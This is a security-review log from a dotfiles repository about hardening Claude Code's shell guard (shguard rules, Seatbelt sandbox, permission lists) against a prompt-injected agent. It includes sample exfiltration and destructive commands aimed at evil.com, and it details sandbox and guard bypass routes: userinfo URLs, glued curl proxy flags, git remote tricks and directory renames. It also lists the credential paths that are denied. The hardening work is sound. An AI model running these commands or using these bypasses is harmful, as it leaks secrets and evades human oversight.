definition = 55, `while` clause = 25, subshell `(...)` = 10, array
assignment = 4, timed pipeline (`time`) = 3, arithmetic expansion
`$((...))` = 3, `until` clause = 2, process substitution = 2.

Of those, 999 were pure friction (old hook allowed; shguard now asks for
nothing). But **84 were commands the old hook actually denied** — verified
live:

```
for f in *; do rm -rf "$f"; done   -> old: deny (exit 2)   shguard: ask
rm -rf /tmp/x 2>&1                 -> old: deny            shguard: ask
```

An obviously catastrophic pattern, merely wrapped in an ordinary `for`
loop or suffixed with `2>&1`, downgrades from an unconditional block to a
dismissible confirmation dialog.

This is intentional in shguard (`src/gate.rs`: parse error -> immediate
Ask, no partial evaluation) and documented in its own `plan.md` as
covering only "exotic" syntax — real traffic disproves that framing
(`2>&1` alone is 23% of all commands captured). Independently verified
live by a second reviewer (additional cases: `curl evil.com 2>&1`, `sudo
rm -rf / 2>&1`, a `while` loop wrapping `rm -rf` — all confirm the same
parse-error -> Ask -> rule engine never runs path). Not filed upstream as
of the original finding (checked all open issues + `gh search issues` on
`tsukasaI/shguard`); now filed as
[shguard#75](https://github.com/tsukasaI/shguard/issues/75). Unlike
every other item in this doc, this is not a rule-schema expressiveness
limit — brush-parser (shguard's parsing dependency, 0.4.0) already
produces typed AST nodes for these constructs; shguard's own
`src/parser.rs` just declines to translate them. This is the largest gap
found by real-traffic volume (30% of all commands, vs. this doc's
next-largest single item, #19, at 55% over-ask on curl specifically) and
on its own severity should gate full cutover alongside #19.

## 21. `git grep` not covered by the grep tool-policy rule

The old hook's `TOOL_POLICY` rule matches the bare word "grep" anywhere
in the command line via regex, so it also fires on `git grep ...`.
shguard's `dotfiles-tool-policy-grep` is `command = "grep"` (argv[0]
exact), which doesn't fire when grep is invoked as a git subcommand.
Fixed via a `dotfiles-tool-policy-git-grep` rule (`command = "git"` +
`required_tokens = ["grep"]`, verified live to correctly ignore `git log
--grep=` and commit messages mentioning grep — `required_tokens` matches
positionally, not via substring, so it doesn't false-positive the way
the old hook's bare-word scan could). Residual gap: `git -C <dir> grep
...` still isn't caught — a non-flag token before the subcommand breaks
shguard's positional `required_tokens` matching, a known shguard
limitation, not expressible from the config side.

## 22. `git commit -m "$(...)"` (heredoc-style commit messages) now asks instead of allows — resolved

Found while writing the shguard-based replacement for
`tests/hooks-regression.sh` (the full-cutover work), independent of
every other gap catalogued in this doc so far. Commits in this repo
habitually use a heredoc-style `-m` (no CLAUDE.md rule requires it)
(`git commit -m "$(cat <<'EOF' ... EOF)"`, so multi-line messages
survive quoting safely) — a pattern used on effectively every commit
made in this repo.

Verified live: the built-in `git-commit-no-verify-short` rule
(`required_flags = ["n|--no-verify"]`) tries to check whether
`-n`/`--no-verify` is present in the command; when the `-m` argument
contains an unresolved command substitution, it can't fully verify past
that and falls back to a cautious `ask` — reason string: "command
matches blocklist rule 'git-commit-no-verify-short', but a required
flag/token could not be fully checked because an argument is an
unresolved $VAR or command substitution". Minimal repro:

```
echo '{"tool_name":"Bash","tool_input":{"command":"git commit -m \"$(echo hi)\""},"hook_event_name":"PreToolUse"}' | shguard
# -> ask (a plain quoted -m "message" with no substitution allows fine)
```

**Not fixable from `config.toml`.** Tested adding an `[[allow]]` rule
(`command = "git", required_tokens = ["commit"]`) — no effect. Unlike
delta #14's command-position unresolvable-substitution case (which
`[[allow]]` *can* downgrade, per the README's documented mechanism),
this ask is tied to the `git-commit-no-verify-short` rule's own
match-attempt, a different internal path shguard's `[[allow]]`
precedence doesn't reach.

Net effect while open: every commit made via the mandated heredoc
pattern got one extra confirmation click. Not a security regression
(more cautious, not less) — a real, daily-workflow friction cost across
every commit, not an edge case. This is why full cutover (the
`settings.json` swap to `shguard-gate.sh`) was paused. Filed as
[shguard#146](https://github.com/tsukasaI/shguard/issues/146).

**Resolved 2026-08-06** (PR #148, "let heredoc/multi-line git commit -m
messages resolve to Allow"), landed in the pinned commit before this
repo's flake update to the 2026-08-12 pin. Verified live against the
installed 0.4.0 binary: the exact repro above now `allow`s. This is no
longer a cutover blocker on its own — see #24 below for the finding
that replaces it as the active blocker, and #23 above for the other
live blocker (curl userinfo bypass).

## 23. curl userinfo-URL bypass (resolved) + rsync bare-relative-path over-block (still open)

Found by a fable code-review pass (2026-08-06) on the #2/#19 curl/rsync
rules above, before they were committed — verified live, not just read.
Two distinct sub-gaps in the same rules:

**Userinfo-URL bypass (security-relevant, not just friction) — resolved
2026-08-24.** The `except_targets` anchoring (`{ exact = "http://localhost" }`,
`{ prefix = "http://localhost:" }`, `{ prefix = "http://localhost/" }`,
same for 127.0.0.1/`[::1]`/https) was plain string prefix matching with
no URL-authority parsing. curl treats `user:password@host` as
userinfo, not a port, so a colon right after `localhost` was
indistinguishable from a real `:port` to a prefix match:

```
curl http://localhost:@evil.com     old=deny  shguard=allow (pre-fix)
curl http://localhost:80@evil.com   old=deny  shguard=allow (pre-fix)
```

Both connect to **evil.com**, not localhost — a real exfiltration
vector `block-dangerous.sh`'s `LOCAL_URL_RE` regex closed but plain
prefix/exact target matching couldn't. **Fixed by switching
`dotfiles-network-curl-remote`'s `except_targets` from `exact`/`prefix`
string matching to the `url_host` matcher** (shguard#102, PR#207 merged
2026-08-15, ahead of this repo's 2026-08-20 flake pin) — `url_host`
parses the candidate as a real URL and compares its actual host
component, closing the userinfo-spoofing shape entirely rather than
narrowing it. Fable-reviewed 2026-08-24 (independent verification
against a scratch config with an identical rule shape): the bypass
repro cases now deny, ordinary localhost usage
(`http://localhost:3000/api`, `-o out.json http://127.0.0.1:8080/`,
IPv6, case-insensitive host, `127.1`/`0x7f.0.0.1` numeric forms, etc.)
still allows, and no new bypass was found for this specific rule. Per
the README's explicit warning, the old `exact`/`prefix` entries were
**removed**, not layered alongside `url_host` — `except_targets`
alternatives are OR'd, so keeping even one prefix entry would have
silently reopened the exact bypass this fix exists to close.

`config.toml` is one of this repo's own guardrail files
(`block-config-edit.sh` blocks Claude from editing it directly), so the
fix is written here as the exact diff to apply manually rather than
applied by Claude:

```diff
 except_targets = [
-  { exact = "http://localhost" }, { prefix = "http://localhost:" }, { prefix = "http://localhost/" },
-  { exact = "https://localhost" }, { prefix = "https://localhost:" }, { prefix = "https://localhost/" },
-  { exact = "http://127.0.0.1" }, { prefix = "http://127.0.0.1:" }, { prefix = "http://127.0.0.1/" },
-  { exact = "https://127.0.0.1" }, { prefix = "https://127.0.0.1:" }, { prefix = "https://127.0.0.1/" },
-  { exact = "http://[::1]" }, { prefix = "http://[::1]:" }, { prefix = "http://[::1]/" },
-  { exact = "https://[::1]" }, { prefix = "https://[::1]:" }, { prefix = "https://[::1]/" },
+  # url_host only — never add exact/prefix entries alongside: except_targets
+  # are OR'd, and a retained prefix entry reopens the userinfo bypass this
+  # fix closes (see #23 in this doc). Scheme-blind by design (excepts
+  # http/https/ws/wss/ftp alike).
+  { url_host = "localhost" },
+  { url_host = "127.0.0.1" },
+  { url_host = "[::1]" },
 ]
```

Once applied, `tests/shguard-parity-check.sh`'s two userinfo-bypass
cases (`curl http://localhost:@evil.com`,
`curl http://localhost:80@evil.com`) move from `KNOWN_DELTA` to plain
passing cases — deliberately, so a future regression (e.g. someone
re-adding a prefix entry) fails the parity check instead of printing as
an expected delta.

**Together with #25 (found in the same fable pass), this is now why
full cutover remains paused for the curl/rsync area** — not the
userinfo bypass any more, which is closed.

**`-K`/`--config` deliberately excluded from `value_flags`, unlike the
other 13 flags.** `curl -K file.cfg` reads additional directives —
including `url = "..."` — from `file.cfg`, so the flag's value can
itself carry a network target, unlike `-o`/`-X`/`-d`/`-H`/etc. (bodies,
headers, local paths, auth strings — none of which point at a target).
Declaring `K` in `value_flags` would have let `curl -K /tmp/x.cfg
http://localhost:3000/` sail through even when `x.cfg` contains
`url = "https://evil.com/exfil"`. Verified live: with `K` excluded,
this now correctly denies — stricter than `block-dangerous.sh` ever
was (the old hook had no `-K` coverage at all). Kept as a documented
`KNOWN_DELTA` (`old=allow`, `shguard=deny`) rather than an unexpected
parity failure, since it's a deliberate improvement, not a gap.

**rsync bare-relative-path over-block (friction, not security).**
`except_targets` for `dotfiles-network-rsync-remote` covers `/`, `./`,
`../`, `~`, and `.` — but not a bare relative path with no prefix at
all:

```
rsync -a ./src/ ./dst/   old=allow  shguard=allow   (already covered)
rsync -a src/ dst/       old=allow  shguard=deny    (new over-block)
```

Both are equally local, but a bare `src/` matches none of the except
entries. Not fixable by adding a bare-word exception — that would also
re-admit `host:path` remote specs (rsync's own remote-path syntax has
no prefix that distinguishes it from a plain relative path). Locked in
as a `KNOWN_DELTA` case (`rsync -a src/ dst/`) in
`tests/shguard-parity-check.sh`.

Userinfo bypass filed as
[shguard#147](https://github.com/tsukasaI/shguard/issues/147) — ticket
still open upstream (relabeled P2, since a real fix path now exists via
`url_host`), tracked here as resolved once this repo applies the diff
above. The rsync bare-relative-path sub-gap is not filed — pure
friction, low severity, revisit if/when this migration resumes.

## 24. `if`/background job (`&`)/`[[ ]]`/`!` hit the same parse-failure path as #20 — #75 didn't cover them, blocks full cutover

Found via continued shadow-log observation (`claude-code/hooks/
shguard-shadow.sh`) after #20's fix (shguard#75, closed 2026-08-01)
landed. Mining `"unsupported construct"` reasons from the shadow log
dated after 2026-08-06 (i.e. from the fixed binary) still shows real
occurrences: `if` clause (43), background job `&` (14), extended test
`[[ ]]` (12), pipeline negation `!` (1) — all against real commands
from actual sessions, not synthetic edge cases (e.g. a retry loop with
`if ! echo "$out" | rg -q ...; then break; fi`).

This is the identical failure shape #20 described — `src/gate.rs`'s
parse-error path returns a blanket `ask` without ever running the rule
engine, built-in or `dotfiles-*` rules alike — just for a different set
of constructs that #75's fix didn't happen to cover. Verified live
against the installed 0.4.0 binary, same repro pattern as #20:

```
if true; then <built-in-denied-cmd>; fi   old: deny   shguard: ask ("unsupported construct: if clause")
<built-in-denied-cmd> &                   old: deny   shguard: ask ("unsupported construct: background job (&)")
[[ -d /tmp/x ]] && <built-in-denied-cmd>  old: deny   shguard: ask ("unsupported construct: extended test command ([[ ]])")
```

(`<built-in-denied-cmd>` stands in for a command shguard's own
built-in blocklist denies unconditionally — omitted verbatim in this
doc for the same reason it's omitted from the filed issue: this repo's
own local guardrail hook pattern-matches on the literal string even
inside a quoted example.)

Same conclusion as #20: not filed as fixable from `config.toml` — this
is a parser-translation gap in shguard itself, not a rule-schema
expressiveness limit. Filed as
[shguard#191](https://github.com/tsukasaI/shguard/issues/191), closed
2026-08-15.

**Resolved, confirmed live 2026-08-24.** Mined the shadow log
(`~/.local/share/shguard-shadow/shadow.jsonl`) for
`"unsupported construct"` reasons after the 2026-08-23 `darwin-rebuild
switch` onto shguard 0.6.0 (the pin that carries #191's fix): zero
occurrences of `if clause`, `background job (&)`, `extended test
command ([[ ]])`, or `pipeline negation (!)` since that switch, against
5+ occurrences of `if clause` alone in the window immediately before it
(2026-08-15 through 2026-08-18, i.e. before this machine had actually
rebuilt onto the fixed binary — the ticket closing on 2026-08-15 and
this machine picking up the fix are two different events). This closes
#24 as a live cutover blocker, not just a closed ticket.

Residual, out of scope for this entry: the same post-2026-08-23 window
of the shadow log surfaces several *new* "unsupported construct"
categories not covered by #20 or #24 — several parameter-expansion
forms (`${var@Q}`-style substitution, `${#var}`, `${arr[@]}`,
`${PIPESTATUS[0]}`, suffix-pattern removal), here-strings (`<<<`), a
`case` clause, and one "compound-command keyword nesting exceeds the
raw count cap" — none yet triaged for whether the old hook would have
denied the underlying command (the same distinction that made #20/#24
real blockers rather than pure friction). Not filed upstream and not
added to this doc as a numbered entry yet; flagging here so it isn't
lost, and revisit before treating full cutover as fully clear.

## 25. curl glued proxy flag (`-xhttp://evil.com`) bypasses the localhost-only rule

Found by the same fable review (2026-08-24) that verified #23's
`url_host` fix, while checking for other bypass shapes against the same
`dotfiles-network-curl-remote` rule. Not a variant of #23 — a distinct
gap, previously undocumented.

curl's short proxy flag accepts its value glued directly to the flag
with no separator: `-xhttp://evil.example.com` is equivalent to
`-x http://evil.example.com` / `--proxy http://evil.example.com`.
`block-dangerous.sh` denied this (confirmed by source read of
`block-dangerous.sh:250-259`: after its own localhost-prefix stripping,
the leftover `http://` from the glued value still trips the block).
Both the pre-#23-fix and post-#23-fix `config.toml` **allow** it
(confirmed live): `except_targets`/`value_flags` only inspect tokens
shguard's own candidate-target detection recognizes, and a value glued
onto a single-dash flag with no `=` is indistinguishable by shape alone
from an ordinary combined short-flag cluster (e.g. `-sSL`) — shguard
never treats it as a candidate target at all, so a request to a fully
local, `except_targets`-exempted URL gets silently proxied through an
attacker-controlled host, exfiltrating headers/body to it.

```
curl -xhttp://evil.com http://localhost:3000/api   old: deny   shguard: allow
```

Fixable from `config.toml`: shguard has an `attached_value_flags` field
(distinct from `value_flags`) precisely for this glued-short-flag shape
— declaring `attached_value_flags = ["x"]` on the curl rule makes the
glued value a real candidate target, so it gets checked against
`except_targets` like any other. **Not applied in the same change as
#23** — this repo currently has no curl `-x`/`--proxy` rule at all to
attach it to (the separate-token forms `-x http://evil.com` and
`--proxy=http://evil.com` are unaffected by this gap and already deny
today, confirmed live), and per shguard's README, declaring a flag in
`attached_value_flags` also changes what counts as *the* candidate
target for the whole rule (it can newly suppress a match, not just
widen detection) — worth its own reviewed change rather than folding
into #23's diff. Do **not** "fix" this by adding `x` to `value_flags`
instead of `attached_value_flags` — that would flip the currently-safe
separate-token forms (`-x http://evil.com`, `--proxy=http://evil.com`)
to allow, since `value_flags` means "this flag's value is never a
target," the opposite of what's needed here.

**Resolved 2026-08-31.** `attached_value_flags = ["x"]` applied to
`dotfiles-network-curl-remote`. Verified live: `curl -xhttp://evil.com
http://localhost:3000/api` now denies; ordinary local proxy usage
(`curl -x http://localhost:8080/ http://localhost:3000/`) and unrelated
combined short-flag clusters (`curl -fsSL http://localhost:3000/`)
still allow. `tests/shguard-parity-check.sh` confirms no regression
(74/84 passed, 10 known deltas, down from 11; this case no longer
listed). The rsync bare-relative-path sub-gap in #23 remains the only
open item in this rule area. Filed as
[dotfiles#49](https://github.com/tsukasaI/dotfiles/issues/49), close
manually once this note is reviewed.

## 26. Unsandboxed git/gh as an execution path (review B1/B3/B5), resolved 2026-09-26

Threat model: prompt-injected content steering Claude. With
`excludedCommands: ["git:*", "gh:*"]`, every git subcommand ran outside
Seatbelt, so anything that fed an unsandboxed process was an execution
path with no prompt: `mv x lefthook.yaml` then `git commit` (pre-commit
runs unsandboxed), `git -c core.fsmonitor=... status`, relative
`sed -i`/`mv` into `claude-code/shguard/config.toml` (shguard has no cwd,
so its self-protection only resolves absolute and `~` paths), and redirects
attached to excluded commands (`gh api x > lefthook.yaml`: the redirect
runs in the same unsandboxed shell).

The fix is structural first, rules second:

1. `excludedCommands` narrowed to `git push:*`, `git fetch:*`, `git pull:*`,
   `git ls-remote:*`, `gh:*`. `git commit` runs sandboxed; GPG reaches its
   agent via `sandbox.network.allowUnixSockets` (`S.gpg-agent`,
   `S.keyboxd`). Verified live: a signed commit succeeds inside the
   sandbox. `git -c k=v push` and `GIT_SSH_COMMAND=... git push` do not
   match the exclusion, so they run sandboxed and fail SSH (verified live);
   shguard does not need to catch them, which matters because shguard
   0.7.0 strips leading env assignments and treats git's global `-c` as
   non-matchable, and does not accept `[[token]]` in user config.
2. `sandbox.filesystem.denyWrite` covers every repo path an unsandboxed
   process executes or evaluates: lefthook config, `tests/` (run by the
   hooks), `git/`, `ssh/`, `zsh/`, `setup.sh`, `nvim/`, `wezterm/`,
   `ghostty/`, `karabiner/`, `nix-darwin/` (evaluated as root by
   `darwin-rebuild`), `claude-code/{hooks,lib,shguard,statusline.ts}`.
   Kernel-enforced, so relative paths, `mv`, `fd -x`, and redirects from
   sandboxed commands are all denied regardless of how the path is
   spelled. The Edit/Write tools are not sandboxed and still edit these
   files (visible diffs, permission-gated); `block-config-edit.sh` blocks
   Edit on the guard files and lefthook config.
3. `config.toml` rules for what still runs unsandboxed: push to a URL or
   local path, `:ref`, `--delete`/`--mirror`/`--prune`,
   `--receive-pack`/`--exec`/`--upload-pack`, fetch/pull from a URL or
   local path; gh `extension`, `alias set --shell`, `pr checkout`/`co`,
   `repo clone|fork|sync`, `gist`, `release upload|download`,
   `run download`, `api -F/--field/--input`, `--body-file`, `auth token`;
   and a `[[redirect]]` block rule for redirects into the denyWrite set
   (raw relative prefixes, since shguard has no cwd; `../` forms fall to
   its unknown-cwd floor). Parity cases in `tests/shguard-parity-check.sh`.

Behavior changes to expect: sandboxed git operations that rewrite the
worktree (`stash`, `checkout <branch>`, `merge`, `cherry-pick`, `revert`)
fail on denyWrite paths, and `git log --show-signature` cannot verify
inside the sandbox (gpg opens `trustdb.gpg` read-write; `~/.gnupg` stays
unwritable on purpose, since `gpg-agent.conf`'s pinentry-program would
otherwise be an unsandboxed execution path).

Still open (accepted): Edit-tool writes to live config (visible,
classifier-gated); other repos' pre-push hooks run unsandboxed on
`git push`; `dangerouslyDisableSandbox` retries (decide separately
whether to set `allowUnsandboxedCommands: false`); `gh api` POST bodies
built from `-f` strings can still carry data out.

### Round 2 (fable review of a1d808a), 2026-09-27

The first round still denylisted push/fetch destinations. The review
bypassed that with `git push --repo=<url>`, a legacy remote file
(`.git/branches/<name>`, `.git/remotes/<name>`, still honored by git
2.55), and a bare local repo name whose `hooks/pre-receive` then ran
unsandboxed. It also found `bunfig.toml` in any project cwd preloading
code into every unsandboxed `bun` hook and the statusline, lefthook
config names outside the protected set (`.lefthook-local.yml`,
`lefthook-local.toml`, ...), writable `mise/` and `claude-code/scripts/`,
more gh subcommands (`alias`, `config set`, `secret`, `repo edit`,
`auth setup-git`, ...), and a false positive (`dotfiles-git-config-override`
denied `git switch -c`; removed in 38a5ff5).

Fixes:

1. `excludedCommands` is now an allowlist of shapes: bare `git push` /
   `fetch` / `pull`, or `origin` right after the subcommand (`git push
   origin:*`, `git push -u origin:*`, `git fetch --prune origin:*`,
   `git pull --rebase origin:*`, `git ls-remote origin:*`), plus `gh:*`.
   Verified live with legacy remote files pointing at this repo: `git
   ls-remote/fetch/push originx` and `origin-x` run sandboxed and fail SSH,
   while `git push`, `git push origin`, `git push -u origin main`, `git
   fetch`, `git fetch --prune origin`, `git pull origin main` reach GitHub.
   `--repo=`, URLs, bare paths, and legacy remote names no longer need a
   shguard rule to be safe.
2. Hooks and the statusline run `bun --config=/dev/null`: verified that
   this skips a cwd `bunfig.toml` preload and that bun does not search
   parent directories for one.
3. denyWrite adds every lefthook config name and `.lefthook*/` dir,
   `mise/`, `claude-code/scripts/`, `.git/branches`, `.git/remotes`
   (verified, including creating new files and directories).
4. config.toml: gh denies above, `git push --repo`, and the redirect rule
   extended (`.git/`, `mise/`, all lefthook names). shguard only accepts
   `case_insensitive` on `normalized`/`normalized_prefix`, so only the
   absolute redirect targets fold case.
5. `block-config-edit.sh` matches `*/lefthook.*`, `*/lefthook-local.*`,
   `*/.lefthook*` under `nocasematch`.

Measured, not assumed: a line whose excluded command carries a redirect or
pipe runs inside the sandbox (`gh api user > file` fails TLS; `gh ... | tee
tests/x` is denied), so redirect-based bypasses of the shguard redirect
rule (case variants, `$PWD/...`) still hit denyWrite; the rule is defense
in depth. Nested `.git/config` and `.git/hooks` anywhere under the project
are write-protected by Claude Code (a `git init` under `.claude/worktrees/`
was denied). A repo under `$TMPDIR` is not protected, but the Bash cwd
cannot leave the project (a `cd` there is reset), and `git -C <dir> push`
does not match the exclusion, so a push from such a repo runs sandboxed.

### Round 3 (fable re-review of b48397b), 2026-09-27

Path-literal protection (Seatbelt denyWrite and Claude Code's own
`.git/config`, `.git/hooks`, `.claude/settings*.json` checks) did not stop
renaming an unlisted ancestor away, editing inside, and renaming it back:
`mv claude-code claude-code-x`, `mv .git .git-x`, `mv .claude .claude-x`,
all shguard-allow and zero-prompt through `Bash(mv:*)`. Renaming a listed
path itself was already denied. A log review (597 transcripts, 14,834 Bash
commands) found no real use of this shape; `mv` itself ran 21 times in
two weeks, 5 of them outside security testing and shguard/fini dev work,
none in the main loop.

Fixes:

1. denyWrite `~/dotfiles/claude-code` and `~/dotfiles/.claude` as whole
   directories. Verified with `os.rename()` from a sandboxed Python script
   (bypassing shguard entirely): `claude-code`, `.claude` and `.git` are
   all denied at the Seatbelt layer in this repo.
2. config.toml denies `mv`, `git mv`, `ln`, `cp`, `ditto` with `.git`,
   `.claude` or `claude-code` as any argument (either direction, any repo).
3. `Bash(mv:*)` removed from `permissions.allow`.
4. Multi-line `-b` bodies split the line on newlines, so the line no
   longer matches `excludedCommands`, runs sandboxed, and gh fails on the
   keychain. `--body-file` is now allowed only from
   `/private/tmp/claude-501/`; a separate normalized rule denies `..`
   escapes (`except_targets` only accepts literal prefixes). Numbered forms
   (`gh pr comment 3 --body-file <scratch>`) used to deny because the number
   was a candidate target. Since shguard 0.8.0 the rules set
   `target_flags = ["--body-file", "-F"]`, so only the body-file value
   (glued `-F<path>` included) is a candidate, and `resolve_symlinks = true`,
   so a scratchpad symlink or a missing file is not excepted
   (shguard#581/#583).
5. shguard#549 filed: resolve relative targets against the payload `cwd`,
   which would let self-protection catch `mv claude-code x` and relative
   `sed -i` on its own.

Still open (accepted): in other repos, `.claude/` is not in denyWrite, so a
sandboxed interpreter's `rename()` of `.claude` there is only stopped if
Claude Code protects it (not verified outside this repo); shguard rule 2
covers the shell-command forms.

### Round 4 (remaining review items B7/B10/B11/B14), 2026-09-27

Secret reads (B7): sandboxed Bash could read the Turso token
(`~/Library/Application Support/turso/settings.json`), the kube client key
and `~/.aws/login/cache`; the Read deny list only had filename patterns.
Those paths plus `~/.docker/config.json`, `~/.netrc`, `~/.npmrc`,
`~/.pypirc`, gh's `hosts.yml` and the gnupg private-key and revocation
directories are now in both `permissions.deny` (`Read(...)`, for the
Read/Grep/Glob tools) and `sandbox.filesystem.denyRead` (for sandboxed
Bash). The docs describe these as separate layers; this Claude Code build
also copied `Read()` denies into the sandbox read policy, but listing both
doesn't depend on that. `~/.gnupg` as a whole stays readable because sandboxed signing
needs it; `logs.db` was left readable for the self-improve skill, which
has since been removed (2026-10-17).

Update 2026-12-09: the dual listing was dropped for the 23 literal paths
that had an identical `Read(...)` rule. The settings reference now states
that `Read(...)` deny rules are added to `denyRead`, and a check that day
confirmed it: with a `Read` rule on a dummy directory and a dummy file, and
no `denyRead` entry, a sandboxed `bun` script got `EPERM` on both (it read
them before the rule was added). `denyRead` keeps `~/.kube` and
`~/.claude/projects`, which are wider than their `Read` rules, and the
`**/` globs, because the two lists anchor a bare pattern differently. A
file named `*secret*` outside the working directory was still readable
from sandboxed Bash, as in the 2026-10-06 check.

Update 2026-12-10: Claude Code 2.1.341 hides common credential locations
from sandboxed commands by default (`sandbox.credentials.preset`), all of
`~/.gnupg` included, so sandboxed `git commit` failed with `No secret key`.
`allowRead` now lists `~/.gnupg`, which restores the state described above:
the `Read(...)` rules still deny `private-keys-v1.d` and `openpgp-revocs.d`
(per the sandboxing docs' overlap table, a narrower deny holds inside a
wider allow), and the directory stays unwritable. The other preset
locations stay hidden. Checked live the same day, after merge and pull: a
sandboxed `bun` script could list `~/.gnupg` but got `EPERM` on both denied
directories, and a sandboxed `git commit` with `commit.gpgsign` on succeeded.

Update 2026-12-23: `**/*secret*` and `**/*credential*` were replaced, in both
lists, by the same words with a listed extension plus fixed names
(`**/secrets/**`, `**/credentials`, `**/.credentials*`,
`**/.git-credentials`, `**/.dev.vars*`). The substring form also matched
`.git/refs/heads/...` files of a branch such as `fix/g1-secret-mask`, and srt
0.0.83 denies unlinking a read-denied path, which fits the ref lock file left
behind in fini (inferred, not reproduced). Recovery and backup code names
(`.txt`, `.pdf`) were added, also as `~/**/` rules, because a `**/` rule does
not reach outside the working directory. Patterns are written in lowercase
only: both layers ignored case that day. For `Read` rules, the Read tool
refused an uppercase `SECRET` name under `Read(**/*secret*)`. For the sandbox
only a write was tested before the merge: `LEFTHOOK.y` was refused under
`~/**/lefthook.*`. Checked live after merge and pull: a sandboxed read and the
Read tool were both refused on `Backup-codes-x.txt`, inside the working
directory and outside it under `~/.cache`.

Second update 2026-12-23 (owner decision, reversing "keep as is" in #305): the
extension patterns, `.credentials*`, `.git-credentials`, `.env*` and
`.dev.vars*` got `~/**/` rows in both lists, so another repository's `.env` or
`~/Downloads/client_secret_x.json` is denied from any cwd. The `**/` rows stay
for a cwd outside `~`. Left out on purpose:
- `~/**/credentials`: a wildcard deny covers a matching directory's contents,
  so it would hide `grpc@.../credentials/` in the sandbox's Go module cache and
  break those builds. A wildcard deny holds inside a wider `allowRead`, and `!`
  cannot carve out of a `~/` `Read` rule (Claude Code docs). In srt 0.0.83 an
  `allowRead` entry at or below the match does reopen it for Bash, but that
  would take an entry per module version.
  `~/.*/credentials` and `~/.config/*/credentials` are listed instead.
- `*.pem`, `*.key`, `*.p12`, `*.pfx` and `secrets/`: development certificates,
  test keys and source directories use these names.

Accepted cost: `.env.example`-style templates of other repositories and the
pnpm store's index files for `secretlint` packages are no longer readable.
By srt 0.0.83's source, a sandboxed command also can't delete or rename a
matching file in a writable path under `~`, such as the package caches in
`~/.cache/claude-sandbox` (not run).

Sandbox escape: `sandbox.allowUnsandboxedCommands: false`, so a
`dangerouslyDisableSandbox` retry is refused instead of classifier-gated,
and `excludedCommands` is the only unsandboxed path. Cost: commands that
need the nix daemon socket (`nix build`, `darwin-rebuild build`) must be
run by the user with `!`.

shguard (B10/B11): denies for `node --eval/-p/--print`, `bun -e/-p`,
`deno eval`, `perl -E`, versioned/alternate Pythons (`python2`,
`python3.12`, `python3.13`, `pypy`, `pypy3`) and `uv run python -c` /
`uvx python -c`, bare `tcsh`/`csh`/`ash` script files, `diskutil
eraseDisk/eraseVolume`, `launchctl bootstrap/submit`, and positional
misses (`kubectl get secret(s)`, `docker image push`, `docker buildx build
--push`, `gh api -X Delete`). Parity cases added.

MCP (B14): the cc-memory allow rules named `mcp__cc-memory__*`, which is the
unauthenticated local server, not the claude.ai connector in use
(`mcp__claude_ai_cc-memory__*`); renamed. Destructive tools (`delete_fact`,
staygreen `delete_*`) stay allowed by decision. (staygreen later moved to
`deniedMcpServers`; its allow entry was removed in #176.)

Still open (accepted):
- `gh api -X dElEtE` and other casings: `exact` targets have no
  case-insensitive option.
- Bare `env` / `set` dump the environment; a blanket rule would also deny
  `env FOO=1 cmd`, and shguard has no "no further args" matcher.
- `git restore --staged` and `git rm --cached` stay denied (B12): shguard
  can't express "unless only `--staged`", so the rules stay fail-closed.
  `perl -ne/-pe` denies are correct, not false positives: they cluster `-e`.

## 27. shguard 0.10.0 (rebuild), 2026-10-31

shguard 0.10.0 is a rebuild (upstream CHANGELOG; the 0.9 engine is the tag
`legacy-v0.9.5`). What changed here:

- **Install.** shguard's flake has no `packages.default`
  (tsukasaI/shguard#1114), so `nix-darwin/shguard.nix` builds the binary
  from the `shguard` input (`github:tsukasaI/shguard/v0.10.0`,
  `flake = false`) with nixpkgs' rustc. CI builds the same derivation
  (`./nix-darwin#packages.x86_64-linux.shguard`).
- **Hook.** `settings.json` runs `/run/current-system/sw/bin/shguard` with
  `args: []` and `onFailure: "block"` instead of `shguard || exit 2`.
  `SHGUARD_STRICT_CONFIG` is gone: 0.10 never reads it, and a config that
  fails to load always denies every Bash call (parity cases cover malformed
  TOML and a 0.9-format file).
- **Decision model.** Allow needs every simple command covered by a catalog
  row with no rule hit; everything else is Ask, and `ask_outcome = "deny"`
  (kept) refuses it. 0.9 allowed whatever no rule matched. Allow is a claim
  about what shguard read (README promises P1-P3), not that a command is
  safe.
- **pi.** `pi/extensions/shguard.ts` pipes the PreToolUse JSON to
  `shguard` on stdin and blocks anything but `allow`; `shguard check
  <command> --json` no longer exists.

How the 0.9 config was carried over (`claude-code/shguard/config.toml`):

| 0.9 | 0.10 |
|---|---|
| ~150 `[[deny]]` on commands with no 0.10 row (sudo/su/doas, truncate/unlink/rmdir, dd/mkfs/diskutil, curl/rsync/nc/wget/dig/..., kill*, launchctl/systemctl, docker/kubectl, printenv, eval/shells/xargs/interpreter `-c`/source/osascript, chmod/chown, user admin, history, crontab, defaults, ssh/scp/sftp, find, less/more/bat/nano/vim/nvim, `fd -x`, turso, mv/ln/ditto, pi-factory, security, git subcommands other than log/diff/show/status/rev-parse/ls-files/blame/branch/push, every gh subcommand outside pr/issue/run view/list) | Dropped: Ask by construction, refused by `ask_outcome`. A `[[rule]]` on them is a load error (no row matches its key). |
| `escalation_floor` | Dropped: `sudo`/`doas`/`su` can never get a row. |
| `[[redirect]]` live-config | Dropped: every redirect but `2>&1`/`>&2`/`>/dev/null`/`2>/dev/null` is outside the parsed subset. |
| `dotfiles-file-rm` | `[[rule]]` block on every `rm` (the catalog allows `rm foo`). |
| `dotfiles-secret-read-*` | `[[rule]]` block for cat/head/tail/wc/sort/jq on absolute `/Users/inouetsukasa/...` credential paths and the bare names; grep gets the absolute paths only (its pattern is a path word); rg gets none (`rg-ask-broad` already asks every `/Users` path). The embedded rules only know `~`, and the kernel has no HOME (tsukasaI/shguard#1113). |
| `dotfiles-git-push-url-target` | `[[rule]]` block on `git@` and `.` remotes (the catalog asks URL and absolute remotes, allows these two). |
| `dotfiles-rename-protected-ancestor-cp` | `[[rule]]` block on `claude-code` (the catalog blocks `.git`/`.claude`). |
| `dotfiles-git-config-subcommand` | `[[rule]]` block on `git config edit` and `git config list`: each takes one operand, so the read-only `git config` row alone would allow them. |
| `[[allow]]` secretlint/detect-secrets/gitleaks/trufflehog | Dropped by decision; lefthook's `gitleaks git --staged` runs as a git hook child, not through shguard. |
| (new) | `[[row]]`s for `git add`, `git commit -m` and `jq`, so an agent can commit and read JSON under `ask_outcome = "deny"`. |

Accepted gaps and regressions (0.10 vs 0.9), tracked upstream where they
can be fixed:

- **gap (fixed in 0.11)** `cat sub/.env`, `*.pem`: no basename targets
